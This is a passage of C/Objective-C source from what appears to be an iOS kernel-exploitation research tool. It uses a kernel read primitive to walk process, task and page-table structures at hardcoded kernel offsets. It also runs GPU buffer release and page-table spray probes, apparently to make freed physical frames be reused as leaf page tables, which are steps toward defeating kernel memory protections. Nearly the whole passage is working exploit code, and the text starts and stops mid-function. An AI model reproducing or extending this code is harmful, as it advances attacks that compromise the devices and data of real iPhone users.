           atomic_load_explicit(&gFL_StaleRawNew, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleRawMarker, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleRawData, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleRawPte, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleRawOther, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleRawMixed, memory_order_relaxed),
           atomic_load_explicit(&gFL_StaleProbeErr, memory_order_relaxed));
    if (atomic_load_explicit(&gFL_StaleVA2Probes, memory_order_relaxed) ||
        atomic_load_explicit(&gFL_StaleVA2New, memory_order_relaxed)) {
        fl_log("v1.11 va2 probes=%lu new=%lu other=%lu",
               atomic_load_explicit(&gFL_StaleVA2Probes, memory_order_relaxed),
               atomic_load_explicit(&gFL_StaleVA2New, memory_order_relaxed),
               atomic_load_explicit(&gFL_StaleVA2Other, memory_order_relaxed));
    }
    (void)fm; (void)fd; (void)fp; (void)fz; (void)fo;
    for (int i = 0; i < FL_V38_STRATS; i++) {
        fl_log("v1.11 S%d raw=%lu m=%lu z=%lu n=%lu r=%lu d=%lu p=%lu o=%lu",
               i,
               atomic_load_explicit(&gFL_S38Raw[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_S38Magic[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_S38Zero[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_S38New[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_S38Rec[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_S38Data[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_S38Pte[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_S38Other[i], memory_order_relaxed));
    }
    for (int i = 0; i < FL_V38_PHASES; i++) {
        fl_log("v1.11 P%d raw=%lu m=%lu z=%lu n=%lu r=%lu d=%lu p=%lu o=%lu",
               i,
               atomic_load_explicit(&gFL_P38Raw[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_P38Magic[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_P38Zero[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_P38New[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_P38Rec[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_P38Data[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_P38Pte[i], memory_order_relaxed),
               atomic_load_explicit(&gFL_P38Other[i], memory_order_relaxed));
    }
}

static void fl_phase4_fte_probe(void);

static void *debug_phase_worker(void *arg)
{
    (void)arg;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        if (gFL_DebugFd < 0) {
            usleep(100);
            continue;
        }
        // Phase 0: quiesce GPU, clean pages, fault them back as DEBUG RX.
        atomic_store_explicit(&gFL_DebugPhase, 0, memory_order_release);
        atomic_store_explicit(&gFL_DebugRawVA, 0, memory_order_release);
        atomic_store_explicit(&gFL_GpuPrimed, 0, memory_order_release);
        atomic_store_explicit(&gFL_GpuReleased, 0, memory_order_release);
        usleep(1000);
        (void)fsync(gFL_DebugFd);
        usleep(1500);
        // Phase 2: GPU prime + hold a no-copy MTLBuffer over the DEBUG pages.
        atomic_store_explicit(&gFL_DebugPhase, 2, memory_order_release);
        atomic_fetch_add_explicit(&gFL_DebugPhaseCycles, 1,
                                  memory_order_relaxed);
        if (gFLGMMU) {
            for (int i = 0; i < 500; i++) {
                if (atomic_load_explicit(&gFL_GpuPrimed, memory_order_acquire))
                    break;
                usleep(100);
            }
        }
        // Phase 3: release victim (IOMMU unregister) before any retype.
        atomic_store_explicit(&gFL_DebugPhase, 3, memory_order_release);
        if (gFLGMMU) {
            for (int i = 0; i < 500; i++) {
                if (atomic_load_explicit(&gFL_GpuReleased, memory_order_acquire))
                    break;
                usleep(100);
            }
        }
        // Phase 1: pwrite triggers DEBUG->DEFAULT retype after IOMMU release.
        atomic_store_explicit(&gFL_DebugPhase, 1, memory_order_release);
        usleep(1500);
        // Phase 4: raw GPU-address probe after the retype.
        atomic_store_explicit(&gFL_DebugPhase, 4, memory_order_release);
        fl_phase4_fte_probe();
        usleep(3000);
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Terminus KRW read-only pmap / PAPT page-table telemetry
// ---------------------------------------------------------------------------

#if SPTM_FL_HAVE_TERMINUS

#define FL_KRW_PAPT_MAX 64u
#define FL_KRW_TWIG_MAX 4u
#define FL_KRW_TABLE_MASK 0x0000ffffffffc000ULL

typedef struct {
    uint64_t pa;
    uint64_t va;
    uint64_t pages;
} fl_papt_range_t;

typedef struct {
    int active;
    int papt_ready;
    int pmap_ready;
    uint32_t va_bits;
    uint64_t slide;
    uint64_t pmap;
    uint64_t map;
    uint64_t root_va;
    uint64_t root_pa;
    fl_papt_range_t papt[FL_KRW_PAPT_MAX];
    unsigned npapt;
    uint64_t last_l3[FL_KRW_TWIG_MAX];
    unsigned l3_changes;
    int fte_ready;
    uint64_t frame_table;
    uint64_t vm_first_phys;
    uint64_t pv_head_table;
    int last_file_type;
    unsigned long file_type_changes;
    uint8_t last_l3_type[FL_KRW_TWIG_MAX];
    unsigned long l3_type_changes;
    unsigned long l3_type_anomalies;
} fl_krw_state_t;

static fl_krw_state_t gFLKRW;

static bool fl_krw_rd64(uint64_t addr, uint64_t *out)
{
    if (!addr || !out) return false;
    return krw_kreadbuf(addr, out, sizeof(*out)) == KRWStatusOK;
}

static bool fl_is_aperture_addr(uint64_t a)
{
    return a != 0 && (a >> 40) == 0xfffffdULL;
}

static uint64_t fl_sign_extend_ptr(uint64_t a, unsigned bits)
{
    if (bits == 0 || bits > 48) bits = 42;
    uint64_t mask = (1ULL << bits) - 1ULL;
    uint64_t low = a & mask;
    uint64_t sign = 1ULL << (bits - 1);
    uint64_t canonical = (low & sign) ? (low | ~mask) : low;
    if (bits == 42) {
        uint64_t tag = a & 0x0F00000000000000ULL;
        canonical = (canonical & ~0x0F00000000000000ULL) | tag;
    }
    return canonical;
}

// Mirrors Terminus/LARA pointer canonicalization without depending on LARA's
// kernel_base globals: keep already-canonical (optionally MTE-tagged) pointers,
// otherwise rebuild the canonical address from the low VA bits.
static uint64_t fl_norm_ptr(uint64_t raw)
{
    if (!raw) return 0;
    unsigned bits = gFLKRW.va_bits ? gFLKRW.va_bits : 42;
    uint64_t normalized = raw | 0x0F00000000000000ULL;
    if (fl_sign_extend_ptr(normalized, bits) == normalized) return raw;
    uint64_t decoded = fl_sign_extend_ptr(raw, bits);
    return decoded ? decoded : raw;
}

static bool fl_krw_pa_alias(uint64_t pa, uint64_t *alias)
{
    if (!alias || !pa || (pa & (gPageSize - 1))) return false;
    for (unsigned i = 0; i < gFLKRW.npapt; i++) {
        const fl_papt_range_t *r = &gFLKRW.papt[i];
        uint64_t span = r->pages * 0x4000ULL;
        if (pa < r->pa || pa - r->pa >= span) continue;
        uint64_t a = r->va + (pa - r->pa);
        if (!a || (a >> 48) != 0xffffULL) return false;
        *alias = a;
        return true;
    }
    return false;
}

static bool fl_krw_load_papt(void)
{
    if (gFLKRW.papt_ready) return true;
    if (!krw_is_ready()) return false;
    if (getpagesize() != 0x4000) return false;

    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (!docs.length) return false;
    NSString *path = [docs stringByAppendingPathComponent:
                     @"krw-slide-cache.plist"];
    NSDictionary *cache = [NSDictionary dictionaryWithContentsOfFile:path];
    if (![cache isKindOfClass:NSDictionary.class]) return false;
    NSDictionary *layout = cache[@"kernel_layout"];
    if (![layout isKindOfClass:NSDictionary.class]) return false;

    uint64_t slide = [cache[@"slide"] unsignedLongLongValue];
    uint64_t countField =
        [layout[@"socket_aperture_count"] unsignedLongLongValue];
    uint64_t tableField =
        [layout[@"socket_aperture_table"] unsignedLongLongValue];
    if (!slide || !countField || !tableField) return false;

    KRWInfo info = krw_info();
    gFLKRW.va_bits =
        ((info.kernelBase >> 40) == 0xffffffULL) ? 39u : 42u;
    gFLKRW.slide = slide;

    uint64_t raw = 0;
    if (!fl_krw_rd64(countField + slide, &raw)) return false;
    uint64_t countPtr = fl_norm_ptr(raw);
    uint64_t countWord = 0;
    if (!countPtr || !fl_krw_rd64(countPtr, &countWord) ||
        countWord == 0 || countWord > FL_KRW_PAPT_MAX) {
        return false;
    }

    if (!fl_krw_rd64(tableField + slide, &raw)) return false;
    uint64_t tablePtr = fl_norm_ptr(raw);
    if (!tablePtr) return false;

    unsigned n = (unsigned)countWord;
    for (unsigned i = 0; i < n; i++) {
        uint64_t e[3] = {0, 0, 0};
        if (krw_kreadbuf(tablePtr + (uint64_t)i * 24ULL, e,
                         sizeof(e)) != KRWStatusOK) {
            return false;
        }
        uint64_t pa = e[0], rawVa = e[1], pages = e[2];
        if (!pa || (pa & 0x3fffULL) || pages == 0 ||
            pages > 0x100000ULL) {
            return false;
        }
        uint64_t span = 0;
        uint64_t paEnd = 0;
        if (__builtin_mul_overflow(pages, 0x4000ULL, &span) ||
            __builtin_add_overflow(pa, span, &paEnd)) {
            return false;
        }
        uint64_t va = fl_is_aperture_addr(rawVa) ? rawVa
                                                  : fl_norm_ptr(rawVa);
        if (!va || (va & 0x3fffULL)) return false;
        uint64_t vaEnd = 0;
        if (__builtin_add_overflow(va, span, &vaEnd) ||
            ((vaEnd - 1) >> 48) != 0xffffULL) {
            return false;
        }
        gFLKRW.papt[gFLKRW.npapt++] =
            (fl_papt_range_t){ .pa = pa, .va = va, .pages = pages };
    }
    if (gFLKRW.npapt == 0) return false;
    gFLKRW.papt_ready = 1;
    return true;
}

static uint32_t fl_pidhash32(uint32_t pid)
{
    pid ^= pid >> 16;
    pid *= 0x7feb352dU;
    pid ^= pid >> 15;
    pid *= 0x846ca68bU;
    pid ^= pid >> 16;
    return pid;
}

// Resolve our own proc through Terminus's exact-build PID-hash descriptor,
// using only fixed XNU offsets validated on the target (no LARA offsets file).
static uint64_t fl_find_proc_by_pid(pid_t want_pid)
{
    uint64_t descAddr = 0;
    int dst = krw_pid_hash_descriptor(&descAddr);
    if (dst != KRWStatusOK || !descAddr) {
        fl_log("krw probe: pidhash descriptor unavailable status=%d addr=0x%llx",
               dst, descAddr);
        return 0;
    }
    uint64_t descriptor = 0;
    if (!fl_krw_rd64(descAddr, &descriptor)) {
        fl_log("krw probe: pidhash descriptor read failed addr=0x%llx", descAddr);
        return 0;
    }
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        fl_log("krw probe: pidhash bad shift descriptor=0x%llx shift=%u",
               descriptor, shift);
        return 0;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        fl_log("krw probe: pidhash bad mask descriptor=0x%llx mask=0x%llx",
               descriptor, mask);
        return 0;
    }
    uint64_t table = fl_norm_ptr(descriptor | 0x00ff000000000000ULL);
    if (!table || (table & 7)) {
        fl_log("krw probe: pidhash bad table descriptor=0x%llx table=0x%llx",
               descriptor, table);
        return 0;
    }

    uint32_t index = fl_pidhash32((uint32_t)want_pid) & (uint32_t)mask;
    uint64_t rawLink = 0;
    if (!fl_krw_rd64(table + (uint64_t)index * 8ULL, &rawLink)) {
        fl_log("krw probe: pidhash bucket read failed table=0x%llx index=%u",
               table, index);
        return 0;
    }
    fl_log("krw probe: pidhash descAddr=0x%llx descriptor=0x%llx "
           "table=0x%llx index=%u bucket=0x%llx",
           descAddr, descriptor, table, index, rawLink);
    for (unsigned chain = 0; chain < 16 && rawLink; chain++) {
        uint64_t link = fl_norm_ptr(rawLink);
        if (!link || (link & 7) || link < 0xa0) {
            fl_log("krw probe: pidhash bad link=0x%llx raw=0x%llx chain=%u",
                   link, rawLink, chain);
            return 0;
        }
        uint64_t proc = link - 0xa0;
        uint32_t pid = 0;
        if (krw_kreadbuf(proc + 0x60, &pid, sizeof(pid)) != KRWStatusOK) {
            fl_log("krw probe: pidhash pid read failed proc=0x%llx", proc);
            return 0;
        }
        fl_log("krw probe: pidhash chain=%u proc=0x%llx pid=%u (want %d)",
               chain, proc, pid, want_pid);
        if (pid == (uint32_t)want_pid) return proc;
        if (!fl_krw_rd64(link, &rawLink)) return 0;
    }
    return 0;
}

static uint64_t fl_find_self_proc(void)
{
    return fl_find_proc_by_pid(getpid());
}

static bool fl_krw_init_pmap(void)
{
    if (gFLKRW.pmap_ready) return true;
    uint64_t proc = fl_find_self_proc();
    if (!proc) {
        fl_log("krw probe: self proc not found");
        return false;
    }
    uint64_t rawProcRo = 0, rawTask = 0, rawMap = 0, rawPmap = 0;
    if (!fl_krw_rd64(proc + 0x18, &rawProcRo)) {
        fl_log("krw probe: proc_ro read failed proc=0x%llx", proc);
        return false;
    }
    uint64_t procRo = fl_norm_ptr(rawProcRo);
    if (!procRo || !fl_krw_rd64(procRo + 0x8, &rawTask)) {
        fl_log("krw probe: task read failed proc_ro raw=0x%llx norm=0x%llx",
               rawProcRo, procRo);
        return false;
    }
    uint64_t task = fl_norm_ptr(rawTask);
    if (!task || !fl_krw_rd64(task + 0x28, &rawMap)) {
        fl_log("krw probe: vm_map read failed task raw=0x%llx norm=0x%llx",
               rawTask, task);
        return false;
    }
    uint64_t map = fl_norm_ptr(rawMap);
    if (!map || !fl_krw_rd64(map + 0x58, &rawPmap)) {
        fl_log("krw probe: pmap read failed map raw=0x%llx norm=0x%llx",
               rawMap, map);
        return false;
    }
    uint64_t pmap = fl_norm_ptr(rawPmap);
    if (!pmap) {
        fl_log("krw probe: bad pmap raw=0x%llx", rawPmap);
        return false;
    }

    uint64_t rawRootVa = 0, rootPa = 0;
    if (!fl_krw_rd64(pmap + 0, &rawRootVa) ||
        !fl_krw_rd64(pmap + 8, &rootPa)) {
        fl_log("krw probe: root read failed pmap=0x%llx", pmap);
        return false;
    }
    uint64_t rootVa = fl_is_aperture_addr(rawRootVa)
                          ? rawRootVa
                          : fl_norm_ptr(rawRootVa);
    uint64_t mask = gPageSize - 1;
    // Match Terminus's own socket-setup validation: rootVA is the kernel or
    // PAPT mapping of the root table and must agree with rootPA in its low
    // page-offset bits. The low bits are not necessarily zero on this layout.
    if (!rootVa || !rootPa || (rootVa & mask) != (rootPa & mask)) {
        fl_log("krw probe: bad root pmap=0x%llx rawVa=0x%llx va=0x%llx pa=0x%llx",
               pmap, rawRootVa, rootVa, rootPa);
        return false;
    }
    gFLKRW.pmap = pmap;
    gFLKRW.map = map;
    gFLKRW.root_va = rootVa;
    gFLKRW.root_pa = rootPa;
    gFLKRW.pmap_ready = 1;
    fl_log("krw probe: self chain proc=0x%llx proc_ro=0x%llx task=0x%llx "
           "map=0x%llx pmap=0x%llx", proc, procRo, task, map, pmap);
    return true;
}

// Walk root -> mid -> leaf table entry and return the leaf table PA. Does not
// require any valid leaf PTE, so sampling works whether the twig is currently
// mapped or empty.
static bool fl_krw_find_leaf_table(uint64_t va, uint64_t *midPa,
                                   uint64_t *leafPa)
{
    if (!gFLKRW.papt_ready || !gFLKRW.pmap_ready) return false;
    static const unsigned shifts[3] = { 36, 25, 14 };
    uint64_t masks[3] = {
        gFLKRW.va_bits == 42 ? 0x3fULL : 0x7ULL, 0x7ffULL, 0x7ffULL
    };
    uint64_t table = gFLKRW.root_va;
    for (int level = 0; level < 2; level++) {
        uint64_t idx = (va >> shifts[level]) & masks[level];
        uint64_t entry = 0;
        if (!fl_krw_rd64(table + idx * 8ULL, &entry)) return false;
        if ((entry & 3ULL) != 3ULL) return false;
        uint64_t childPa = entry & FL_KRW_TABLE_MASK;
        if (!childPa || (childPa & (gPageSize - 1))) return false;
        uint64_t childVa = 0;
        if (!fl_krw_pa_alias(childPa, &childVa)) return false;
        if (level == 0) {
            if (midPa) *midPa = childPa;
        } else {
            if (leafPa) *leafPa = childPa;
            return true;
        }
        table = childVa;
    }
    return false;
}

static bool fl_krw_probe_address(uint64_t va, uint64_t expect)
{
    uint64_t midPa = 0, leafPa = 0, leafVa = 0;
    if (!fl_krw_find_leaf_table(va, &midPa, &leafPa) ||
        !fl_krw_pa_alias(leafPa, &leafVa)) {
        fl_log("krw probe: leaf table walk failed va=0x%llx", va);
        return false;
    }
    uint64_t idx = (va >> 14) & 0x7ffULL;
    uint64_t pte = 0;
    if (!fl_krw_rd64(leafVa + idx * 8ULL, &pte) ||
        (pte & 3ULL) != 3ULL) {
        fl_log("krw probe: leaf pte invalid va=0x%llx pte=0x%llx",
               va, pte);
        return false;
    }
    uint64_t dataPa = pte & FL_KRW_TABLE_MASK;
    uint64_t dataAlias = 0;
    if (!fl_krw_pa_alias(dataPa, &dataAlias)) {
        fl_log("krw probe: data pa 0x%llx absent from aperture", dataPa);
        return false;
    }
    uint64_t got = 0;
    if (krw_kreadbuf(dataAlias + (va & (gPageSize - 1)), &got,
                     sizeof(got)) != KRWStatusOK) {
        fl_log("krw probe: data alias read failed");
        return false;
    }
    fl_log("krw probe: pmap=0x%llx root=0x%llx/0x%llx mid=0x%llx "
           "l3=0x%llx pte=0x%llx data=0x%llx got=0x%llx expect=0x%llx %s",
           gFLKRW.pmap, gFLKRW.root_va, gFLKRW.root_pa, midPa, leafPa,
           pte, dataPa, got, expect, got == expect ? "OK" : "MISMATCH");
    return got == expect;
}

static bool fl_krw_pte_for_va(uint64_t va, uint64_t *pteOut,
                              uint64_t *leafPaOut)
{
    uint64_t leafPa = 0, leafVa = 0, e = 0;
    if (!fl_krw_find_leaf_table(va, NULL, &leafPa) ||
        !fl_krw_pa_alias(leafPa, &leafVa)) {
        return false;
    }
    uint64_t idx = (va >> 14) & 0x7ffULL;
    if (!fl_krw_rd64(leafVa + idx * 8ULL, &e)) return false;
    if ((e & 3ULL) != 3ULL) return false;
    if (pteOut) *pteOut = e;
    if (leafPaOut) *leafPaOut = leafPa;
    return true;
}

static bool fl_krw_telemetry_active(void)
{
    return gFLKRW.active != 0;
}

static bool fl_krw_probe_page_pa(uint64_t va, uint64_t *dataPa,
                                 uint64_t *leafPa)
{
    if (!gFLKRW.active || !gPageSize) return false;
    uint64_t pte = 0, l3 = 0;
    if (!fl_krw_pte_for_va(va, &pte, &l3)) return false;
    if (dataPa)
        *dataPa = (pte & FL_KRW_TABLE_MASK) | (va & (gPageSize - 1));
    if (leafPa) *leafPa = l3;
    return true;
}

static void fl_krw_probe_gpu_release_reuse(void)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!gFLKRW.active || !gFLKRW.fte_ready || !gPTBase || !gTwigSpan ||
        !gPageSize || !gMTLDevice || !gFLGMMU) {
        fl_log("v1.11 gpu-release probe: skipped (krw=%d fte=%d pt=%d mtl=%d "
               "gmmu=%d)", gFLKRW.active ? 1 : 0, gFLKRW.fte_ready ? 1 : 0,
               gPTBase ? 1 : 0, gMTLDevice ? 1 : 0, gFLGMMU ? 1 : 0);
        return;
    }
    const size_t pg = gPageSize;
    const size_t words = pg / sizeof(uint32_t);
    enum { SPR = 32, BATCHES = 4, NS = 6 };
    static const char *stage_names[NS] = {
        "before", "primed", "released", "waited_ref0", "after_spray", "x"
    };
    unsigned long primedTotal = 0, failTotal = 0;
    unsigned long leafReuse = 0, dataReuse = 0;
    unsigned long preLeafReuse = 0, preDataReuse = 0;
    unsigned long preRefHeld = 0, preAnomaly = 0;
    unsigned long ref0Total = 0, trackedTotal = 0;
    unsigned long waitMaxUs = 0, waitSumUs = 0;
    uint8_t st[NS] = {0}, sf[NS] = {0};
    uint16_t sl[NS] = {0};
    uint64_t slo[NS] = {0}, shi[NS] = {0};
    int sok[NS] = {0};
    int logged = 0;
    for (int batch = 0; batch < BATCHES; batch++) {
        uint64_t pas[SPR];
        uint8_t *pages[SPR];
        int np = 0;
        NSMutableArray *victims = [NSMutableArray arrayWithCapacity:SPR];
        uint64_t samplePa = 0;
        for (int b = 0; b < SPR; b++) {
            pas[b] = 0; pages[b] = NULL;
            uint8_t *p = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p == MAP_FAILED) continue;
            pages[b] = p;
            for (size_t k = 0; k < words; k++) ((uint32_t *)p)[k] = 0xA5A50000u | (uint32_t)b;
            uint64_t pa = 0, lf = 0;
            if (!fl_krw_probe_page_pa((uint64_t)p, &pa, &lf)) continue;
            if (b == 0 && batch == 0) {
                uint64_t lo = 0, hi = 0; uint8_t t = 0, f = 0; uint32_t l = 0;
                if (fl_krw_fte_raw(pa, &lo, &hi) &&
                    fl_krw_fte_read(pa, &t, &f, &l)) {
                    sok[0] = 1; st[0] = t; sf[0] = f; sl[0] = (uint16_t)l;
                    slo[0] = lo; shi[0] = hi;
                }
            }
            @autoreleasepool {
                id<MTLBuffer> victim =
                    [gMTLDevice newBufferWithBytesNoCopy:p
                                                  length:pg
                                                 options:MTLResourceStorageModeShared
                                             deallocator:^(void *q, NSUInteger l) {
                    (void)q; (void)l;
                    atomic_fetch_add_explicit(&gFL_GpuRelDeallocs, 1,
                                              memory_order_relaxed);
                }];
                if (!victim) continue;
                NSError *err = nil;
                if (![gFLGMMU legacyCopyFrom:victim words:words error:&err])
                    continue;
                [victims addObject:victim];
                pas[b] = pa;
                np++;
                if (!samplePa) samplePa = pa;
            }
        }
        primedTotal += (unsigned long)np;
        if (np == 0) {
            for (int b = 0; b < SPR; b++) if (pages[b]) munmap(pages[b], pg);
            continue;
        }
        if (batch == 0 && samplePa && !sok[1]) {
            uint64_t lo = 0, hi = 0; uint8_t t = 0, f = 0; uint32_t l = 0;
            if (fl_krw_fte_raw(samplePa, &lo, &hi) &&
                fl_krw_fte_read(samplePa, &t, &f, &l)) {
                sok[1] = 1; st[1] = t; sf[1] = f; sl[1] = (uint16_t)l;
                slo[1] = lo; shi[1] = hi;
            }
        }
        for (int b = 0; b < SPR; b++) {
            if (pages[b]) { munmap(pages[b], pg); pages[b] = NULL; }
        }
        unsigned long dBefore = atomic_load_explicit(&gFL_GpuRelDeallocs,
                                                     memory_order_relaxed);
        [victims removeAllObjects];
        unsigned long dAfter = atomic_load_explicit(&gFL_GpuRelDeallocs,
                                                    memory_order_relaxed);
        if (batch == 0 && samplePa && !sok[2]) {
            uint64_t lo = 0, hi = 0; uint8_t t = 0, f = 0; uint32_t l = 0;
            if (fl_krw_fte_raw(samplePa, &lo, &hi) &&
                fl_krw_fte_read(samplePa, &t, &f, &l)) {
                sok[2] = 1; st[2] = t; sf[2] = f; sl[2] = (uint16_t)l;
                slo[2] = lo; shi[2] = hi;
            }
        }
        /* Pre-unpin spray: can a leaf table grab a GPU frame while its FTE
         * refcount is still non-zero? */
        {
            uint8_t *tpre[SPR];
            int held = 0;
            for (int b = 0; b < SPR; b++) {
                if (!pas[b]) continue;
                uint64_t lo = 0, hi = 0;
                if (fl_krw_fte_raw(pas[b], &lo, &hi) &&
                    (uint32_t)(hi >> 32) != 0) held++;
            }
            preRefHeld += (unsigned long)held;
            for (int b = 0; b < SPR; b++) {
                tpre[b] = NULL;
                uint8_t *tw = gPTBase + (size_t)(16 + b) * gTwigSpan;
                uint8_t *mp = mmap(tw, pg, PROT_READ | PROT_WRITE,
                                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
                if (mp == MAP_FAILED) continue;
                tpre[b] = tw;
                mp[0] = 0x77;
                uint64_t dpa = 0, lpa = 0;
                if (!fl_krw_probe_page_pa((uint64_t)tw, &dpa, &lpa)) continue;
                for (int j = 0; j < SPR; j++) {
                    if (!pas[j]) continue;
                    if (lpa == pas[j]) {
                        preLeafReuse++;
                        uint64_t lo = 0, hi = 0;
                        int h = -1;
                        if (fl_krw_fte_raw(pas[j], &lo, &hi))
                            h = (int)(uint32_t)(hi >> 32);
                        if (h > 0) preAnomaly++;
                        if (logged < 12) {
                            logged++;
                            fl_log("v1.11 gpu-release PRE-LEAF-REUSE batch=%d "
                                   "pa=0x%llx ref_now=%d", batch,
                                   (unsigned long long)pas[j], h);
                        }
                    } else if (dpa == pas[j]) {
                        preDataReuse++;
                        uint64_t lo = 0, hi = 0;
                        if (fl_krw_fte_raw(pas[j], &lo, &hi) &&
                            (uint32_t)(hi >> 32) != 0)
                            preAnomaly++;
                    }
                }
            }
            for (int b = 0; b < SPR; b++) {
                if (tpre[b]) {
                    (void)mmap(tpre[b], pg, PROT_NONE,
                               MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
                }
            }
            fl_log("v1.11 gpu-release batch=%d pre_spray held=%d/%d "
                   "leaf_reuse=%lu data_reuse=%lu anomalies=%lu",
                   batch, held, np, preLeafReuse, preDataReuse, preAnomaly);
        }
        /* Poll all live PAs until their FTE refcount reaches 0. */
        int ref0 = 0;
        int remaining[SPR];
        for (int b = 0; b < SPR; b++) remaining[b] = pas[b] ? 1 : 0;
        unsigned long waited = 0;
        for (int spin = 0; spin < 4000; spin++) {
            ref0 = 0;
            bool any = false;
            for (int b = 0; b < SPR; b++) {
                if (!remaining[b]) { ref0++; continue; }
                uint64_t lo = 0, hi = 0;
                if (fl_krw_fte_raw(pas[b], &lo, &hi)) {
                    if ((uint32_t)(hi >> 32) == 0) {
                        remaining[b] = 0;
                        ref0++;
                    } else {
                        any = true;
                    }
                } else {
                    any = true;
                }
            }
            if (!any) break;
            usleep(50);
            waited += 50;
        }
        ref0Total += (unsigned long)ref0;
        trackedTotal += (unsigned long)np;
        waitSumUs += waited;
        if (waited > waitMaxUs) waitMaxUs = waited;
        fl_log("v1.11 gpu-release batch=%d primed=%d released_deallocs=%lu "
               "ref0=%d/%d waited_us=%lu", batch, np, dAfter - dBefore,
               ref0, np, waited);
        if (batch == 0 && samplePa && !sok[3]) {
            uint64_t lo = 0, hi = 0; uint8_t t = 0, f = 0; uint32_t l = 0;
            if (fl_krw_fte_raw(samplePa, &lo, &hi) &&
                fl_krw_fte_read(samplePa, &t, &f, &l)) {
                sok[3] = 1; st[3] = t; sf[3] = f; sl[3] = (uint16_t)l;
                slo[3] = lo; shi[3] = hi;
            }
        }
        /* Spray 32 leaf tables and compare all 32 released PAs. */
        uint8_t *tv[SPR];
        for (int b = 0; b < SPR; b++) {
            tv[b] = NULL;
            uint8_t *tw = gPTBase + (size_t)(16 + b) * gTwigSpan;
            uint8_t *mp = mmap(tw, pg, PROT_READ | PROT_WRITE,
                               MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (mp == MAP_FAILED) continue;
            tv[b] = tw;
            mp[0] = 0x77;
            uint64_t dpa = 0, lpa = 0;
            if (!fl_krw_probe_page_pa((uint64_t)tw, &dpa, &lpa)) continue;
            for (int j = 0; j < SPR; j++) {
                if (!pas[j]) continue;
                if (lpa == pas[j]) {
                    leafReuse++;
                    if (logged < 8) {
                        logged++;
                        fl_log("v1.11 gpu-release LEAF-REUSE batch=%d pa=0x%llx",
                               batch, (unsigned long long)pas[j]);
                    }
                } else if (dpa == pas[j]) {
                    dataReuse++;
                }
            }
        }
        if (batch == 0 && samplePa && !sok[4]) {
            uint64_t lo = 0, hi = 0; uint8_t t = 0, f = 0; uint32_t l = 0;
            if (fl_krw_fte_raw(samplePa, &lo, &hi) &&
                fl_krw_fte_read(samplePa, &t, &f, &l)) {
                sok[4] = 1; st[4] = t; sf[4] = f; sl[4] = (uint16_t)l;
                slo[4] = lo; shi[4] = hi;
            }
        }
        for (int b = 0; b < SPR; b++) {
            if (tv[b]) {
                (void)mmap(tv[b], pg, PROT_NONE,
                           MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            }
        }
        sched_yield();
    }
    atomic_store_explicit(&gFL_GpuRelRound, (unsigned long)BATCHES,
                          memory_order_relaxed);
    atomic_store_explicit(&gFL_GpuRelPrimeOk, primedTotal,
                          memory_order_relaxed);
    atomic_store_explicit(&gFL_GpuRelPrimeFail, failTotal,
                          memory_order_relaxed);
    atomic_store_explicit(&gFL_GpuRelLeafReuse, leafReuse,
                          memory_order_relaxed);
    atomic_store_explicit(&gFL_GpuRelDataReuse, dataReuse,
                          memory_order_relaxed);
    atomic_store_explicit(&gFL_GpuRelWaitUs, waitSumUs,
                          memory_order_relaxed);
    atomic_store_explicit(&gFL_GpuRelStillHeld, trackedTotal - ref0Total,
                          memory_order_relaxed);
    fl_log("v1.11 gpu-release probe: batches=%d primed=%lu ref0=%lu/%lu "
           "pre_held=%lu pre_leaf=%lu pre_data=%lu pre_anomalies=%lu "
           "post_leaf=%lu post_data=%lu wait_avg_us=%lu wait_max_us=%lu "
           "deallocs=%lu",
           BATCHES, primedTotal, ref0Total, trackedTotal, preRefHeld,
           preLeafReuse, preDataReuse, preAnomaly, leafReuse, dataReuse,
           BATCHES ? waitSumUs / BATCHES : 0, waitMaxUs,
           atomic_load_explicit(&gFL_GpuRelDeallocs, memory_order_relaxed));
    for (int i = 0; i < 5; i++) {
        if (!sok[i]) {
            fl_log("v1.11 gpu-release fte[%s]: unavailable", stage_names[i]);
            continue;
        }
        fl_log("v1.11 gpu-release fte[%s]: t=0x%02x(%s) f=0x%02x l=0x%04x "
               "lo=0x%016llx hi=0x%016llx",
               stage_names[i], st[i], fl_fte_type_name(st[i]), sf[i], sl[i],
               (unsigned long long)slo[i], (unsigned long long)shi[i]);
    }
#else
    fl_log("v1.11 gpu-release probe: unavailable (no Terminus)");
#endif
}

static void fl_krw_probe_frame_recycle(void)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!gFLKRW.active || !gFLKRW.fte_ready || !gPTBase || !gTwigSpan ||
        !gPageSize) {
        fl_log("v1.11 recycle probe: skipped (krw=%d fte=%d pt=%d)",
               gFLKRW.active ? 1 : 0, gFLKRW.fte_ready ? 1 : 0,
               gPTBase ? 1 : 0);
        return;
    }
    const size_t pg = gPageSize;
    enum { RB = 32, RR = 16 };
    if (gPTSpan < (size_t)(16 + RB) * gTwigSpan) {
